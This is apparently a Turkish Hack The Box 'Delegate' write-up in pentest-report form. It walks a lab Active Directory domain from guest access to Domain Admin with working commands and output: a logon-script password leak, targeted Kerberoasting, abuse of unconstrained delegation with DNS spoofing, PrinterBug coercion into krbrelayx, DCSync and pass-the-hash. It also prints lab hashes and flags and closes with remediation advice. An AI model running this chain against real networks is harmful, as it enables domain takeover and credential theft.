---
title: "Hack The Box — Delegate Writeup (CRTP Formatlı Pentest Raporu)"
date: "2026-12-08"
tags: ["Active Directory", "Logon Script Credential Leak", "Targeted Kerberoasting", "GenericWrite", "Unconstrained Delegation", "PrinterBug", "krbrelayx", "DCSync", "CRTP"]
excerpt: "SYSVOL'da bulunan bir giriş betiğinde (logon script) sızdırılan düz metin parolayla başlayan; BloodHound'un ortaya çıkardığı GenericWrite yetkisi üzerinden Targeted Kerberoasting ile ikinci bir kullanıcının ele geçirilmesi, bu kullanıcının 'Delegation Admins' üyeliğiyle bir bilgisayar hesabına Unconstrained Delegation tanımlanması, DNS kaydı sahteciliği ve PrinterBug ile zorlanan kimlik doğrulamanın krbrelayx ile yakalanıp Domain Controller'ın TGT'sinin çalınması ve DCSync ile Domain Admin'e ulaşılması."
read: "19 dk"
---

> Bu rapor, angajman sırasında toplanan gerçek komut/çıktı loglarından derlenmiştir; hatalı/yanlış yazılan komutlar ve tekrarlanan denemeler (örn. ilk `hashcat -m 18200` format hatası, mükerrer `bloodhound-python` çalıştırması) rapora dahil edilmemiş, yalnızca doğru ve başarılı akış belgelenmiştir.

---

## 1. Executive Summary

Bu değerlendirmede `delegate.vl` Active Directory ortamına karşı **sıfır kimlik bilgisiyle** başlanmış ve **Domain Controller (DC1) üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, SYSVOL paylaşımında herkese açık bir **giriş betiğinde (logon script)** sızdırılan düz metin bir parolayla başlamış ve bu parola bir kullanıcı hesabı (`A.Briggs`) için geçerli çıkmıştır. Bu hesapla yapılan **BloodHound** analizinde, `A.Briggs`'in başka bir kullanıcı (`N.Thompson`) üzerinde **`GenericWrite`** yetkisine sahip olduğu tespit edilmiş; bu yetki **Targeted Kerberoasting** tekniğiyle istismar edilerek `N.Thompson`'ın parola hash'i elde edilip kırılmıştır. `N.Thompson`'ın **"Delegation Admins"** grubu üyeliği sayesinde bir bilgisayar hesabı üzerinde kontrol sahibi olduğu görülmüş; bu kontrol kullanılarak söz konusu bilgisayar hesabına **Unconstrained Delegation** tanımlanmış, DNS kaydı saldırgan IP'sine yönlendirilmiş ve **PrinterBug** ile Domain Controller'ın bu sahte bilgisayara kimlik doğrulaması yapması zorlanmıştır. Bu kimlik doğrulama trafiği **krbrelayx** ile yakalanarak Domain Controller'ın **kendi TGT'si** ele geçirilmiş; bu biletle yapılan **DCSync** saldırısıyla Administrator'ın NTLM hash'i elde edilip **Pass-the-Hash** ile tam yönetici erişimi sağlanmıştır.

**Kritiklik:** Kritik — zincir, klasik bir "logon script'te parola" hatasından başlayıp, ardışık iki Active Directory yetki yükseltme tekniğini (Targeted Kerberoasting + Unconstrained Delegation/PrinterBug) art arda zincirleyerek Domain Admin'e ulaşıyor. Bu rapor CRTP müfredatındaki en kritik iki teknik için eksiksiz, adım adım bir referans niteliğindedir.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `DC1.delegate.vl` |
| IP | `10.129.144.100` |
| Domain | `delegate.vl` |
| İşletim Sistemi | Windows Server 2022 (Build 20348) |
| Rolü | Domain Controller |
| Başlangıç Erişimi | Yok (unauthenticated → null/guest SMB) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Guest SMB + RID Brute] → domain kullanıcı listesi çıkarıldı
      │
      ▼
[SYSVOL\...\scripts\users.bat] → düz metin parola sızıntısı
      │ doğrulama: A.Briggs:P4ssw0rd1#123 (SMB/RDP/LDAP geçerli)
      ▼
[BloodHound] → A.Briggs --GenericWrite--> N.Thompson
      │
      ▼
[Targeted Kerberoasting] → N.Thompson için sahte SPN atandı → TGS hash alındı
      │ hashcat (rockyou.txt)
      ▼
[N.Thompson:KALEB_2341] → Evil-WinRM → USER FLAG
      │ BloodHound: N.Thompson ∈ "Delegation Admins" + "Remote Management Users"
      ▼
[N.Thompson → GenericWrite/Control --> bilgisayar hesabı 'burak$']
      │
      ▼
[bloodyAD] → burak$'a TRUSTED_FOR_DELEGATION (Unconstrained Delegation) bayrağı eklendi
      │
      ▼
[dnstool.py] → burak.delegate.vl DNS A kaydı saldırgan IP'sine yönlendirildi
      │ PowerView: burak$'a msDS-AdditionalDnsHostName + SPN (cifs/burak.delegate.vl) eklendi
      ▼
[krbrelayx.py] → burak$ kimliğiyle dinlemeye alındı (unconstrained delegation abuse mode)
      │
      ▼
[PrinterBug (coerce_plus)] → DC1$ burak.delegate.vl'ye kimlik doğrulamaya zorlandı
      │
      ▼
[krbrelayx] → DC1$'in TGT'si (krbtgt için) yakalandı → .ccache
      │
      ▼
[secretsdump -k -no-pass -just-dc] → DCSync → Administrator NTLM hash
      │ Pass-the-Hash
      ▼
[evil-winrm — Administrator] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.144.100 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-08 08:29:39Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: delegate.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: delegate.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DELEGATE
|   NetBIOS_Domain_Name: DELEGATE
|   NetBIOS_Computer_Name: DC1
|   DNS_Domain_Name: delegate.vl
|   DNS_Computer_Name: DC1.delegate.vl
|   DNS_Tree_Name: delegate.vl
|   Product_Version: 10.0.20348
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49256-49670,54696,63693/tcp open msrpc Microsoft Windows RPC
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Standart bir Domain Controller profili; SMB'ye odaklanıldı.

```bash
nxc smb 10.129.144.100 --generate-hosts-file hosts
echo "10.129.144.100 DC1 DC1.delegate.vl delegate.vl" >> /etc/hosts
```

---

### 4.2 Bulgu #1 — RID Brute Force ile Kullanıcı Numaralandırması

```bash
nxc smb 10.129.144.100 -u 'guest' -p '' --rid-brute | grep -i SidTypeUser
```

```text
SMB                      10.129.144.100  445    DC1              500: DELEGATE\Administrator (SidTypeUser)
SMB                      10.129.144.100  445    DC1              501: DELEGATE\Guest (SidTypeUser)
SMB                      10.129.144.100  445    DC1              502: DELEGATE\krbtgt (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1000: DELEGATE\DC1$ (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1104: DELEGATE\A.Briggs (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1105: DELEGATE\b.Brown (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1106: DELEGATE\R.Cooper (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1107: DELEGATE\J.Roberts (SidTypeUser)
SMB                      10.129.144.100  445    DC1              1108: DELEGATE\N.Thompson (SidTypeUser)
```

**Neden:** `guest` hesabı boş parolayla null session açabiliyor (Null Auth açık); bu, normal kullanıcı listeleme yetkimiz olmasa bile RID'leri (500'den itibaren) tek tek deneyerek tüm domain kullanıcılarını çıkarmamızı sağlıyor. Ayrıca `1121: DELEGATE\delegation admins` adlı özel bir grup dikkat çekiyor — bu, ilerleyen aşamalarda kritik rol oynayacak.

---

### 4.3 Bulgu #2 — SYSVOL Giriş Betiğinde (Logon Script) Düz Metin Parola (CWE-798)

```bash
smbclient -N //10.129.144.100/'SYSVOL'
```
```text
smb: \> cd delegate.vl\
smb: \delegate.vl\> cd scripts
smb: \delegate.vl\scripts\> ls
  users.bat                           A      159
smb: \delegate.vl\scripts\> get users.bat
```

```bash
cat users.bat
```
```batch
rem @echo off
net use * /delete /y
net use v: \\dc1\development

if %USERNAME%==A.Briggs net use h: \\fileserver\backups /user:Administrator P4ssw0rd1#123
```

**Etki:** SYSVOL, tüm domain kullanıcıları (ve genelde authenticated/anonymous erişime açık) tarafından okunabilir bir paylaşımdır; giriş betiklerine düz metin kimlik bilgisi gömmek bu yüzden ciddi bir risktir. Burada script, `A.Briggs` giriş yaptığında bir yedekleme paylaşımına `Administrator` kimliğiyle bağlanmayı deniyor — parola `P4ssw0rd1#123`.

**Doğrulama — bu parola gerçekte kimin hesabı için geçerli?**
```bash
nxc smb 10.129.144.100 -u 'A.Briggs' -p 'P4ssw0rd1#123'
nxc rdp 10.129.144.100 -u 'A.Briggs' -p 'P4ssw0rd1#123'
nxc ldap 10.129.144.100 -u 'A.Briggs' -p 'P4ssw0rd1#123'
nxc winrm 10.129.144.100 -u 'A.Briggs' -p 'P4ssw0rd1#123'
```
```text
SMB         10.129.144.100  445    DC1              [+] delegate.vl\A.Briggs:P4ssw0rd1#123
RDP         10.129.144.100  3389   DC1              [+] delegate.vl\A.Briggs:P4ssw0rd1#123
LDAP        10.129.144.100  389    DC1              [+] delegate.vl\A.Briggs:P4ssw0rd1#123
WINRM       10.129.144.100  5985   DC1              [-] delegate.vl\A.Briggs:P4ssw0rd1#123
```

**İlginç nokta:** Script, parolayı `Administrator` hesabı için tanımlamış gibi görünse de, parola gerçekte **`A.Briggs`** hesabının kendi parolasıyla eşleşiyor (SMB/RDP/LDAP'ta doğrulandı, yalnızca WinRM'de hesabın bu protokol için izni yok). Bu, muhtemelen bir **parola yeniden kullanımı** (password reuse) örneği — script yazarı muhtemelen aynı parolayı hem kendi hesabında hem de script içinde kullanmış.

---

### 4.4 Bulgu #3 — BloodHound: GenericWrite Zafiyeti (A.Briggs → N.Thompson)

```bash
bloodhound-python -u 'A.Briggs' -p 'P4ssw0rd1#123' -d delegate.vl -ns 10.129.144.100 -c All
```
```text
INFO: Found AD domain: delegate.vl
INFO: Found 1 computers
INFO: Found 9 users
INFO: Found 53 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Done in 00M 28S
```

> Alternatif toplama yöntemleri (aynı veriyi üretir): `nxc ldap dc1.delegate.vl -u A.Briggs -p 'P4ssw0rd1#123' --bloodhound -c All --dns-server 10.129.144.100` veya `rusthound-ce --domain delegate.vl -u A.Briggs -p P4ssw0rd1#123 --zip`.

Üretilen JSON'lar BloodHound'a yüklenip incelendiğinde:

> **`A.Briggs` hesabı, `N.Thompson` hesabı üzerinde `GenericWrite` yetkisine sahip.**

**Neden kritik:** `GenericWrite`, hedef kullanıcı nesnesinin (hemen hemen) tüm özniteliklerini değiştirebilme anlamına gelir — buna `servicePrincipalName` (SPN) alanı da dahildir. Bir kullanıcının SPN'sini biz belirleyebiliyorsak, **Targeted Kerberoasting** tekniğiyle o kullanıcı için bir Kerberoasting saldırısı "tetikleyebiliriz" — normalde SPN'si olmayan bir kullanıcıyı bile.

---

### 4.5 Bulgu #4 — Targeted Kerberoasting (GenericWrite İstismarı)

**Otomatik yöntem — `targetedKerberoast.py` (SPN atama + TGS isteme + SPN temizleme işlemlerini tek seferde yapar):**

```bash
python3 targetedKerberoast.py -d 'delegate.vl' -u 'A.Briggs' -p 'P4ssw0rd1#123'
```

```text
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (N.Thompson)
$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson*$a5740302439c823142849bc81345048b$c0119fcb5888f950749846506f37b96e113593a15b9e3a43670707b93d0558613a53d594bc23b93b97479f3c211a4b840b13825240d6b589e3c07c3eb257ebbf08280948eec1ef95c71bb8e0331ae8e3ea70856ad3cd86f5b7e078bfd4849515d1a868ec30c19e555d2398c7028f65bb19a0c785c96637e756b789c3a5a299155413dba6c450535a9c4d2b9a6b3def0db2cbf4040cf889702101335e36ef1a174f8bbe65ffc4383772026915a3d366e735d565af8b8d92f633cec3ecf78d3ea26fda0905284aeb58305e1d8752efb8f87a1824bbc3d98781edc7129cb32f7b2b11a6fa946887d835c3c3004f579306331428ed2c9b3028082943354e152f31feb524f66822a0ffae03a3e3a2adba98cebd12fa5e15cfe3bde8a7eba1805ee80c893234adb1a6ed34ff668413c3662b32cab4d84950ff29f7820fa092e41b8fc687532c03088ebfb5efa41e3f84ac3012617d275f63b7e98c1bd2f5c431c6d5984b2bfb1e63c90e0af49c913134d966783f06615d83d6059607dab32fe1b619735b02fd3fc89656843b5e86d528b1e6dfeb15809b0b20f6d964ae59f19f0a421e8d1d8917da3998b2fae48f3db5674ad87d0b3658f769709449cfb4878220398308cb4661844bb08127dadf06baa877f49d2bff39950b34b8aab3a9e0f2a5a16527b1be0268a2cb06eba7b954a6ee1baf749ad3f8a3673d4984cc54c779fda77d64909f0fe7a490cca2b43a99058a41b1fc275e83e543594245a1dc694694ba6feb4a7e6eb89269d744159880e0274b591507595c3782053d80b2bc65ca1a27bb261e59b055bdc17c7e727aba83f80473ba0b582b0bc7bbc027dce16ab8d8ed642d53b06d35ace7f184f46265d18c5e7b651a86036da95046df241f75cad43ff7f2249faa1f5ba0770e95c2b612d68d6053372d37d11179910eeaccbcac5d7b58c791e21518ca7a9d6b3ac5ef2740aa095e0b8d8db7ee9c32d799f208940884dea28e0961aa8fb8dc49e8f23534b73f819814a72bf176a356afbb9e3a8dd77f6127f5296032a455e14830fa2933134005f3ef5fa32fb2b319ce21025819702c8f51bba3085e6c133bb30bcb2b91e7a7dc2ba5027f076f956efc9fd4ee104630e33752c1841e436233de7eccbac3790cee491ef6af978f705ecdd0c056068566b20dd9e8c45258016a4d1a3e2a339bd7a43079a7c4fe36b58f6b0bd07ed85b30060b3d100fecb944efcd9be7cfebbce142cc36bde42fcf3dfa2fa248e9ba02688f73b1187c079c68b8c5b6bd38d0b078770386847090ca91c176901b8359e5fba8d36200ec9b03273e02b4e95d9fee35fb87745fd37e976f38c249d935c75ac328b326c1e7ffdc52a83e32ae8679f2066ac2d440232de7285bb820262a6500e01cbc9425de5e8ccbeb897bbfc823d42467ad35e108f0a7d4ec4b80a25d499b2b561621b81e
```

```bash
hashcat A.Briggs /usr/share/wordlists/rockyou.txt
```
```text
Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
13100 | Kerberos 5, etype 23, TGS-REP | Network Protocol

$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson*$...b81e:KALEB_2341

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

**Kırılan parola:** `N.Thompson:KALEB_2341`

**Manuel/alternatif yöntem (araç olmasaydı aynı şey elle nasıl yapılırdı):**

```powershell
# A.Briggs oturumunda, PowerView ile N.Thompson'a sahte bir SPN ata
Import-Module .\PowerView.ps1
Set-DomainObject -Identity N.Thompson -Set @{serviceprincipalname='nonexistent/HTB'} -Verbose
```
```bash
# Artık N.Thompson'ın bir SPN'si var; klasik Kerberoasting ile hash iste
impacket-GetUserSPNs delegate.vl/A.Briggs:'P4ssw0rd1#123' -dc-ip 10.129.144.100 -request -outputfile nthompson_hash.txt
```
```bash
hashcat -m 13100 nthompson_hash.txt /usr/share/wordlists/rockyou.txt
```
```powershell
# Temizlik — iz bırakmamak için sahte SPN'yi kaldır
Set-DomainObject -Identity N.Thompson -Clear serviceprincipalname
```

**Neden iki yöntem de önemli:** `targetedKerberoast.py` bu üç adımı (SPN ata → TGS iste → SPN temizle) otomatik ve tek komutla yapıyor; ancak CRTP sınavında veya araç olmayan bir ortamda, aynı mantığı PowerView + Impacket ile **elle** tekrarlayabilmek gerekiyor. İkisi de aynı `GenericWrite` zafiyetini istismar ediyor.

---

### 4.6 İlk Erişim ve User Flag

```bash
netexec winrm dc1.delegate.vl -u N.Thompson -p KALEB_2341
```
```text
WINRM       10.129.144.100  5985   DC1              [+] delegate.vl\N.Thompson:KALEB_2341 (Pwn3d!)
```

```bash
evil-winrm -i 10.129.144.100 -u N.Thompson -p KALEB_2341
```
```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\N.Thompson\Documents> cd ..
*Evil-WinRM* PS C:\Users\N.Thompson> cd Desktop
*Evil-WinRM* PS C:\Users\N.Thompson\Desktop> ls

    Directory: C:\Users\N.Thompson\Desktop

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---         12/8/2026  12:28 AM             34 user.txt

*Evil-WinRM* PS C:\Users\N.Thompson\Desktop> cat user.txt
ca92360e34281b3072c68cb8ed465ddd
```

---

### 4.7 Bulgu #5 — Delegation Admins Üyeliği Üzerinden Bilgisayar Hesabı Kontrolü

BloodHound verisinde `N.Thompson`'ın **`Delegation Admins`** ve **`Remote Management Users`** gruplarının üyesi olduğu görüldü. `Delegation Admins`, adından da anlaşılacağı gibi, belirli bilgisayar hesapları üzerinde delegasyon ayarlarını (ve genel nesne özniteliklerini) değiştirme yetkisiyle donatılmış özel bir grup — bu angajmanda kontrolümüzdeki bir bilgisayar hesabı (**`burak$`**) üzerinden bu yetkiyi kullandık.

```bash
bloodyad -d delegate.vl -u N.Thompson -p 'KALEB_2341' --host dc1.delegate.vl add uac 'burak$' -f TRUSTED_FOR_DELEGATION
```
```text
[+] ['TRUSTED_FOR_DELEGATION'] property flags added to burak$'s userAccountControl
```

**Neden bu bayrak kritik:** `TRUSTED_FOR_DELEGATION`, bir bilgisayar/servis hesabının **Unconstrained Delegation**'a sahip olduğunu belirtir. Bu bayrağa sahip bir host'a kimlik doğrulayan **herhangi bir hesabın TGT'si**, o host'un belleğinde (LSASS) **tam yetkiyle, forward edilebilir** şekilde saklanır. Normalde bu bayrağı yalnızca Domain Admins değiştirebilir; burada `Delegation Admins` grup üyeliği aracılığıyla bu kısıtlamayı **kendi kontrolümüzdeki bir bilgisayar hesabı üzerinde** aştık.

---

### 4.8 Bulgu #6 — DNS Kaydı Sahteciliği ve SPN/DNS Hostname Ayarı

**Adım 1 - `burak$`'ın kontrolümüzde olduğunu ve parolasını bildiğimizi (`123456`) kullanarak DNS'e kendi IP'mizi işaret eden bir A kaydı ekle:**
```bash
python3 dnstool.py -u 'delegate.vl\burak$' -p '123456' --action add --record burak.delegate.vl --data 10.10.14.24 --type A -dns-ip 10.129.144.100 dc1.delegate.vl
```
```text
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[-] Adding new record
[+] LDAP operation completed successfully
```

**Adım 2 - `burak$`'ın parolasının NTLM hash'ini hesapla (krbrelayx'in kimlik doğrulaması için gerekecek):**
```bash
python3 -c "import hashlib; print(hashlib.new('md4', '123456'.encode('utf-16le')).hexdigest())"
```
```text
32ed87bdb5fdc5e9cba88547376818d4
```

**Adım 3 - N.Thompson oturumunda, `burak$` bilgisayar nesnesine DNS hostname ve SPN ekle (DNS kaydının ve delegasyonun eşleşmesi için):**
```powershell
upload /home/kali/PowerView.ps1
Import-Module .\PowerView.ps1
Set-DomainObject -Identity 'burak$' -Set @{'msDS-AdditionalDnsHostName'='burak.delegate.vl'; 'serviceprincipalname'='cifs/burak.delegate.vl'} -Verbose
```
```text
Verbose: [Set-DomainObject] Setting 'serviceprincipalname' to 'cifs/burak.delegate.vl' for object 'burak$'
Verbose: [Set-DomainObject] Setting 'msDS-AdditionalDnsHostName' to 'burak.delegate.vl' for object 'burak$'
```

**Neden bu üç parça birlikte çalışıyor:** DNS kaydı (`burak.delegate.vl` → bizim IP) + bilgisayar nesnesinin `msDS-AdditionalDnsHostName`'i (Kerberos'un bu ismi `burak$` ile ilişkilendirmesi) + SPN (`cifs/burak.delegate.vl`, bu isimle gelen bağlantı isteklerinin `burak$` hesabına yönlendirilmesi) üçlüsü sayesinde, bir istemci `burak.delegate.vl`'ye bağlanmaya çalıştığında DNS onu bizim makinemize yönlendiriyor ve Kerberos bunun meşru bir `burak$` bağlantısı olduğunu düşünüyor.

---

### 4.9 Bulgu #7 — krbrelayx ile Unconstrained Delegation İstismarı ve PrinterBug (Coerced Authentication)

**Adım 1 - `burak$`'ın kimliğiyle (NT hash) bir Kerberos relay/capture sunucusu başlat:**
```bash
python3 krbrelayx.py -hashes :32ed87bdb5fdc5e9cba88547376818d4 --interface-ip 10.10.14.24
```
```text
[*] Protocol Client SMB loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Running in export mode (all tickets will be saved to disk). Works with unconstrained delegation attack only.
[*] Running in unconstrained delegation abuse mode using the specified credentials.
[*] Setting up SMB Server
[*] Setting up HTTP Server on port 80
[*] Setting up DNS Server
[*] Servers started, waiting for connections
```

**Adım 2 - PrinterBug ile Domain Controller'ı (`DC1$`) bizim sahte host'umuza (`burak.delegate.vl`) kimlik doğrulamaya zorla:**
```bash
nxc smb 10.129.144.100 -u 'burak$' -p 123456 -M coerce_plus -o LISTENER=burak.delegate.vl METHOD=PrinterBug
```
```text
SMB         10.129.144.100  445    DC1              [+] delegate.vl\burak$:123456
COERCE_PLUS 10.129.144.100  445    DC1              VULNERABLE, PrinterBug
COERCE_PLUS 10.129.144.100  445    DC1              Exploit Success, spoolss\RpcRemoteFindFirstPrinterChangeNotificationEx
```

**Neden PrinterBug:** MS-RPRN (Print System Remote Protocol) üzerindeki `RpcRemoteFindFirstPrinterChangeNotificationEx` çağrısı, Spooler servisi etkinse hedefin (burada DC1) **bizim belirttiğimiz bir host'a** (burak.delegate.vl → bizim IP) SMB üzerinden kimlik doğrulama bağlantısı açmasını tetikler. DC1, `burak$`'ın (Unconstrained Delegation'lı) meşru bir host olduğunu düşündüğü için bu bağlantıyla birlikte **kendi makine hesabının (`DC1$`) TGT'sini de forward ediyor**.

**Sonuç — krbrelayx ekranında:**
```text
[*] SMBD: Received connection from 10.129.144.100
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
```

**Etki:** Artık elimizde **Domain Controller'ın bilgisayar hesabının (`DC1$`) tam TGT'si** var. Bir bilgisayar hesabının TGT'si, DCSync dahil domaindeki hemen her replikasyon/okuma işlemi için kullanılabilir.

---

### 4.10 DCSync ile Domain Admin Hash'inin Ele Geçirilmesi

```bash
export KRB5CCNAME=DC1\$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
impacket-secretsdump -k -no-pass dc1.delegate.vl -just-dc
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c32198ceab4cc695e65045562aa3ee93:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:54999c1daa89d35fbd2e36d01c4a2cf2:::
A.Briggs:1104:aad3b435b51404eeaad3b435b51404ee:8e5a0462f96bc85faf20378e243bc4a3:::
b.Brown:1105:aad3b435b51404eeaad3b435b51404ee:deba71222554122c3634496a0af085a6:::
R.Cooper:1106:aad3b435b51404eeaad3b435b51404ee:17d5f7ab7fc61d80d1b9d156f815add1:::
J.Roberts:1107:aad3b435b51404eeaad3b435b51404ee:4ff255c7ff10d86b5b34b47adc62114f:::
N.Thompson:1108:aad3b435b51404eeaad3b435b51404ee:4b514595c7ad3e2f7bb70e7e61ec1afe:::
DC1$:1000:aad3b435b51404eeaad3b435b51404ee:f7caf5a3e44bac110b9551edd1ddfa3c:::
burak$:4601:aad3b435b51404eeaad3b435b51404ee:32ed87bdb5fdc5e9cba88547376818d4:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f877adcb278c4e178c430440573528db38631785a0afe9281d0dbdd10774848c
Administrator:aes128-cts-hmac-sha1-96:3a25aca9a80dfe5f03cd03ea2dcccafe
Administrator:des-cbc-md5:ce257f16ec25e59e
krbtgt:aes256-cts-hmac-sha1-96:8c4fc32299f7a468f8b359f30ecc2b9df5e55b62bec3c4dcf53db2c47d7a8e93
krbtgt:aes128-cts-hmac-sha1-96:c2267dd0a5ddfee9ea02da78fed7ce70
krbtgt:des-cbc-md5:ef491c5b736bd04c
[*] Cleaning up...
```

**Neden `-k -no-pass`:** Elimizde parola değil, bir Kerberos ccache bileti var; `-k` Kerberos kimlik doğrulamasını zorunlu kılıyor, `-no-pass` ise parola sorulmasını engelliyor çünkü kimlik doğrulama zaten `KRB5CCNAME` ortam değişkenindeki biletle yapılacak.

**Elde edilen kritik veri — Administrator NTLM hash:** `c32198ceab4cc695e65045562aa3ee93`

---

### 4.11 Pass-the-Hash ve Root Flag

```bash
evil-winrm -i 10.129.144.100 -u 'Administrator' -H 'c32198ceab4cc695e65045562aa3ee93'
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> type C:\Users\Administrator\Desktop\root.txt
3ca19e0f3d313f5380e9cce336345733
```

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | RID Brute Force | Tüm domain kullanıcılarının listelenmesi |
| 2 | SYSVOL logon script'te düz metin parola | `A.Briggs` hesabının ele geçirilmesi |
| 3 | GenericWrite (A.Briggs → N.Thompson) | Targeted Kerberoasting ile `N.Thompson` parolasının kırılması (User Flag) |
| 4 | Delegation Admins grup üyeliği | Bir bilgisayar hesabına Unconstrained Delegation tanımlanabilmesi |
| 5 | DNS kaydı sahteciliği + SPN/DNS hostname eşleşmesi | Kimlik doğrulama trafiğinin saldırgana yönlendirilmesi |
| 6 | PrinterBug (coerced authentication) | Domain Controller'ın kendi TGT'sinin forward edilmesi |
| 7 | DCSync | Administrator NTLM hash'inin çekilmesi |
| 8 | Pass-the-Hash | Domain Controller'da tam yönetici kontrolü (Root Flag) |

**Genel Sonuç:** Zincirin başlangıcı (logon script'te parola) tek başına orta risk taşısa da, art arda gelen iki AD-özel teknik (GenericWrite istismarı + Unconstrained Delegation/coercion) sayesinde **sıfırdan Domain Admin'e** kesintisiz ilerlemiştir.

---

## 6. Remediation / Mitigation Önerileri

1. **Logon Script Hijyeni:** SYSVOL'daki `.bat`/`.ps1` script'lerinde **asla** düz metin kimlik bilgisi bulunmamalı; kimlik doğrulama gereken paylaşım bağlantıları için Group Policy Preferences (şifrelenmiş) veya gMSA kullanılmalı.
2. **Parola Yeniden Kullanımının Önlenmesi:** Script içindeki hesap ile gerçek kullanıcı hesabının aynı parolayı paylaşması, parola politikası ve eğitim eksikliğine işaret ediyor; merkezi bir parola yöneticisi/rastgele parola politikası zorunlu kılınmalı.
3. **GenericWrite/ACL Denetimi:** BloodHound ile periyodik tarama yapılmalı; sıradan kullanıcılar arasında `GenericWrite`/`GenericAll` gibi haklar varsa (özellikle farklı departmanlardaki hesaplar arası) nedeni araştırılıp kaldırılmalı.
4. **Unconstrained Delegation'ın Sınırlandırılması:** Mümkün olduğunca hiçbir hesap/bilgisayarda Unconstrained Delegation kullanılmamalı; gerekiyorsa **Constrained Delegation** veya **Resource-Based Constrained Delegation (RBCD)** tercih edilmeli. `Delegation Admins` gibi özel yetkilendirilmiş grupların bu bayrağı değiştirebilmesi düzenli denetlenmeli.
5. **Print Spooler Servisinin Kapatılması:** Domain Controller'larda Print Spooler servisi (PrinterBug'ın istismar ettiği) iş gereksinimleri izin verdiği sürece **devre dışı bırakılmalı** (Microsoft'un da önerdiği gibi).
6. **DNS Kayıt Değişikliklerinin İzlenmesi:** Kimliği doğrulanmış kullanıcıların keyfi DNS A kaydı ekleyebilmesi (`dnstool.py`'nin kullandığı dynamic update) sınırlandırılmalı; kritik DNS bölgelerinde güvenli dinamik güncelleme (secure dynamic update) zorunlu kılınmalı.
7. **DCSync İzleme:** Domain Controller olmayan kaynaklardan gelen replikasyon istekleri (Event ID 4662) için SIEM alarmı kurulmalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `bloodhound-python` + BloodHound GUI, `targetedKerberoast.py`, `PowerView.ps1`, `impacket-GetUserSPNs`, `hashcat`, `evil-winrm`, `bloodyAD`, `krbrelayx (dnstool.py, krbrelayx.py)`, `impacket-secretsdump`

### B. Flags

**User Flag:** `ca92360e34281b3072c68cb8ed465ddd`
**Root Flag:** `3ca19e0f3d313f5380e9cce336345733`
